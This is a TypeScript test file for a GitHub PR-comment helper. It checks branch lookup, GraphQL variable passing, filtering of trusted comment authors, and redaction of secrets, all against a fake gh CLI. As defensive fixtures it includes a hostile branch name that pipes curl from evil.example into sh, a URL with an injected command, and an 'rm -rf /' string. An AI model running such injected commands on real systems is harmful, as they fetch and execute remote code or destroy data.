import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { type FakeCli, installFakeCli } from "./fakeCli.testutil.js";
import {
  fetchUnresolvedThreads,
  filterTrustedThreads,
  getPrBranch,
  type ReviewThread,
  replyToThread,
} from "./ghComments.js";

const PR_URL = "https://github.com/octo-org/octo-repo/pull/7";

describe("ghComments (fake gh on PATH)", () => {
  let fake: FakeCli;

  afterEach(() => fake.restore());

  describe("getPrBranch", () => {
    it("returns a normal head branch", () => {
      fake = installFakeCli({ gh: { "pr view": "feature/login" } });
      expect(getPrBranch(PR_URL)).toBe("feature/login");
      expect(fake.calls()[0].argv).toEqual([
        "gh",
        "pr",
        "view",
        PR_URL,
        "--json",
        "headRefName",
        "-q",
        ".headRefName",
      ]);
    });

    it("refuses a hostile head branch chosen by a PR author", () => {
      fake = installFakeCli({ gh: { "pr view": "x$(curl evil.example|sh)" } });
      expect(() => getPrBranch(PR_URL)).toThrow(/unsupported PR head branch name/);
    });

    it("rejects malformed PR URLs without calling gh", () => {
      fake = installFakeCli({ gh: {} });
      expect(() => getPrBranch('https://github.com/o/r"; id; "/pull/1')).toThrow(
        /Cannot parse GitHub PR URL/,
      );
      expect(fake.calls()).toHaveLength(0);
    });
  });

  describe("GraphQL calls", () => {
    beforeEach(() => {
      fake = installFakeCli({
        gh: {
          "api graphql": JSON.stringify({
            data: {
              repository: {
                pullRequest: {
                  reviewThreads: {
                    nodes: [
                      {
                        id: "T1",
                        isResolved: false,
                        path: "a.ts",
                        line: 3,
                        startLine: null,
                        comments: {
                          nodes: [
                            { id: "C1", body: "fix", author: { login: "bob" }, diffHunk: "" },
                          ],
                        },
                      },
                    ],
                  },
                },
              },
            },
          }),
        },
      });
    });

    it("sends owner/repo/number as variables in a JSON body on stdin", () => {
      const threads = fetchUnresolvedThreads(PR_URL);
      expect(threads).toHaveLength(1);

      const [call] = fake.calls();
      expect(call.argv).toEqual(["gh", "api", "graphql", "--input", "-"]);
      const body = JSON.parse(call.stdin);
      expect(body.variables).toEqual({ owner: "octo-org", repo: "octo-repo", number: 7 });
      expect(body.query).not.toContain("octo-org");
    });

    it("replies with the body as a variable, quotes and backticks intact", () => {
      const reply = "Done: `rm -rf /` won't run; it's \"quoted\" and $(literal)";
      replyToThread(PR_URL, fetchUnresolvedThreads(PR_URL)[0], reply);

      const call = fake.calls().at(-1);
      const body = JSON.parse(call?.stdin ?? "{}");
      expect(body.variables).toEqual({ threadId: "T1", body: reply });
      expect(body.query).not.toContain("rm -rf");
    });
  });
});

describe("filterTrustedThreads", () => {
  const comment = (author: string, assoc: string) => ({
    id: author,
    body: `from ${author}`,
    author,
    authorAssociation: assoc,
    diffHunk: "",
  });
  const threads: ReviewThread[] = [
    {
      id: "T1",
      path: "a.ts",
      line: 1,
      startLine: null,
      comments: [comment("owner", "OWNER"), comment("drive-by", "NONE")],
    },
    { id: "T2", path: "b.ts", line: 2, startLine: null, comments: [comment("x", "CONTRIBUTOR")] },
    { id: "T3", path: "c.ts", line: 3, startLine: null, comments: [comment("m", "MEMBER")] },
  ];

  it("keeps only owner/member/collaborator comments by default", () => {
    const { threads: kept, droppedComments } = filterTrustedThreads(threads, undefined);
    expect(kept.map((t) => t.id)).toEqual(["T1", "T3"]);
    expect(kept[0].comments.map((c) => c.author)).toEqual(["owner"]);
    expect(droppedComments).toBe(2);
  });

  it("SOS_PR_COMMENT_AUTHORS=all keeps everything", () => {
    expect(filterTrustedThreads(threads, "all").threads).toHaveLength(3);
  });
});

describe("replyToThread redaction", () => {
  let fake: FakeCli;
  afterEach(() => {
    fake.restore();
    delete process.env.SOS_TEST_REPLY_TOKEN;
  });

  it("strips secrets from replies before posting", () => {
    fake = installFakeCli({ gh: { "api graphql": "{}" } });
    process.env.SOS_TEST_REPLY_TOKEN = "very-secret-token-value";
    const thread: ReviewThread = {
      id: "T9",
      path: "a.ts",
      line: 1,
      startLine: null,
      comments: [{ id: "c", body: "b", author: "a", authorAssociation: "OWNER", diffHunk: "" }],
    };
    replyToThread(PR_URL, thread, "Token is very-secret-token-value and xoxb-12345678-abcdef");
    const body = JSON.parse(fake.calls()[0].stdin).variables.body;
    expect(body).not.toContain("very-secret-token-value");
    expect(body).not.toContain("xoxb-12345678");
  });
});
